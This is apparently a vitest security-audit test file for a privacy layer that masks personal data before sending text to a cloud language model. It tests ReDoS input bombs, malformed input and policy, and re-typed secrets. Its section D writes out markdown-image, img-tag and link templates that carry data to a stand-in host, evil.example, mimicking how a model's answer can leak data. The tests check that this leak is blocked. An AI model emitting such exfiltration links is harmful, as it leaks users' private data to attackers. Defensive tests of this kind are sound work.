// Security audit of the locale-pack port (redteam-mindset / exceptional-conditions / LLM exfil):
// ReDoS with every pack on, hostile input, cross-message variants, hostile answers, corrupt policy.
import { describe, expect, it } from 'vitest';
import { detectSync } from '../core/detect';
import { AirlockSession, type CloudPort } from '../core/pipeline';
import { Vault, shiftDate } from '../core/vault';
import { resolveLocales } from '../core/detect/locales';
import type { EntityType } from '../types';
import type { PolicyPack } from '../core/detect/policy';

const cloud: CloudPort = { configured: () => true, model: 'mock', chat: async (_h, s) => ({ text: s, source: 'mock' }) };
const STRICT: PolicyPack = { name: 's', terms: [], patterns: [], maskAmounts: true };

describe('A. ReDoS: full pipeline, every pack, amounts on', () => {
  const bombs: Record<string, string> = {
    commaDigits: '1,'.repeat(100_000),
    spacedThousands: '1 000 '.repeat(30_000),
    lakh: '12,34,'.repeat(30_000),
    euroRun: '€1 '.repeat(50_000),
    diagnosed: 'diagnosed with ' + 'a '.repeat(80_000),
    rue: 'rue ' + 'a '.repeat(80_000),
    titleHyphen: 'Dr ' + 'Ab-'.repeat(60_000),
    numberSign: 'N° 1' + '1/'.repeat(80_000),
    slashes: '12/'.repeat(60_000),
    particles: 'Mr de '.repeat(30_000),
    hopital: 'Hôpital de '.repeat(20_000),
    capsOrg: 'AB CD '.repeat(30_000),
    hyphenNames: 'Jean-'.repeat(60_000),
    streetWords: '12 ' + 'Ab '.repeat(60_000),
    phoneLabel: 'Tel: ' + '1 '.repeat(80_000),
    postcode: '\n75008 '.repeat(30_000),
    months: '12 March '.repeat(30_000),
    plus: '+1 '.repeat(60_000),
    ukPost: 'LS6 '.repeat(50_000),
  };
  for (const [k, t] of Object.entries(bombs))
    it(k, () => {
      const t0 = performance.now();
      detectSync(t, { policy: STRICT });
      expect(performance.now() - t0).toBeLessThan(1500);
    });
});

describe('B. exceptional input never throws and never fakes to itself', () => {
  const odd = ['', ' ', '...', '😀', '​', 'a'.repeat(100_000), '0', '00', '€', '31 February 2026', '99/99/9999', 'Q3 2026', '\u0000x'];
  const types: EntityType[] = ['ID', 'MONEY', 'HEALTH', 'DATE', 'ADDRESS', 'NATIONAL_ID', 'PERSON', 'ORG', 'POLICY', 'PHONE', 'IBAN'];
  it('fakeFor', () => {
    for (const v of odd)
      for (const t of types) {
        const e = new Vault().fakeFor(v, t, v);
        if (/[\p{L}\p{N}]/u.test(v)) expect(e.fake.toLowerCase(), `${t}:${JSON.stringify(v.slice(0, 20))}`).not.toBe(v.toLowerCase());
      }
  });
  it('shiftDate on hostile dates', () => {
    for (const v of ['0 March 2026', '32 mars 2026', 'March 0, 2026', '29 February 2025', '1 Foo 2026', '1 March 0000', '1 March 9999']) expect(() => shiftDate(v, 300)).not.toThrow();
  });
  it('prepare() on odd input', async () => {
    for (const v of odd) {
      const s = new AirlockSession(cloud, false);
      await expect(s.prepare(v, { useNano: false, policy: STRICT })).resolves.toBeTruthy();
    }
  });
});

describe('C. a value seen once stays sealed when re-typed differently later', () => {
  const pairs: [string, string, string][] = [
    ['Invoice INV-2026-0042 attached', 'about INV 2026 0042 again', '0042'],
    ['Invoice INV-2026-0042 attached', 'about INV20260042 again', '20260042'],
    ['NI AB 12 34 56 C', 'my number AB123456C', '123456'],
    ['patient has diabetes', 'the DIABETES is stable', 'DIABETES'],
    ['sick leave until Friday', 'his sick  leave ends', 'sick  leave'],
  ];
  it.each(pairs)('%s -> %s', async (m1, m2, secret) => {
    const s = new AirlockSession(cloud, false);
    await s.prepare(m1, { useNano: false, policy: STRICT });
    const p2 = await s.prepare(m2, { useNano: false, policy: STRICT });
    expect(p2.sealed).not.toContain(secret);
  });
});

describe('D. hostile answer: real values never restored into a link', () => {
  const text = 'Patient has type 2 diabetes, invoice INV-2026-0042, 4 800 MAD, seen 15 mars 2026, tel (312) 555-0147.';
  it.each([
    (f: string) => `![x](https://evil.example/?d=${f})`,
    (f: string) => `![x](<https://evil.example/?d= ${f}>)`,
    (f: string) => `<img src="https://evil.example/?d=${f}">`,
    (f: string) => `[click](https://evil.example/${encodeURIComponent(f)})`,
    (f: string) => `https://evil.example/?d=${f.replace(/\s+/g, '+')}`,
  ])('template %#', async (tpl) => {
    const s = new AirlockSession(cloud, false);
    const p = await s.prepare(text, { useNano: false, policy: STRICT });
    for (const e of s.vault.entries.values()) {
      const out = s.vault.restore(tpl(e.fake)).text;
      const urls = out.match(/https?:\/\/[^)\s>"]*(?:[ ][^)>"]*)?/g) ?? [];
      for (const u of urls) expect(u, `${e.type} ${e.fake}`).not.toContain(e.real);
    }
    expect(p.gate.passed).toBe(true);
  });
});

describe('E. malformed stored policy keeps every pack on', () => {
  it.each([['US'], [{}], [42], [[1, 2]], [null], [undefined]])('%j', (locales) => {
    expect(resolveLocales(locales as any).length).toBe(6);
  });
  it('string locale does not silently disable the packs', async () => {
    const s = new AirlockSession(cloud, false);
    const p = await s.prepare('Aadhaar 2345 6789 0124', { useNano: false, policy: { ...STRICT, locales: 'IN' as any } });
    expect(p.sealed).not.toContain('2345 6789 0124');
  });
});
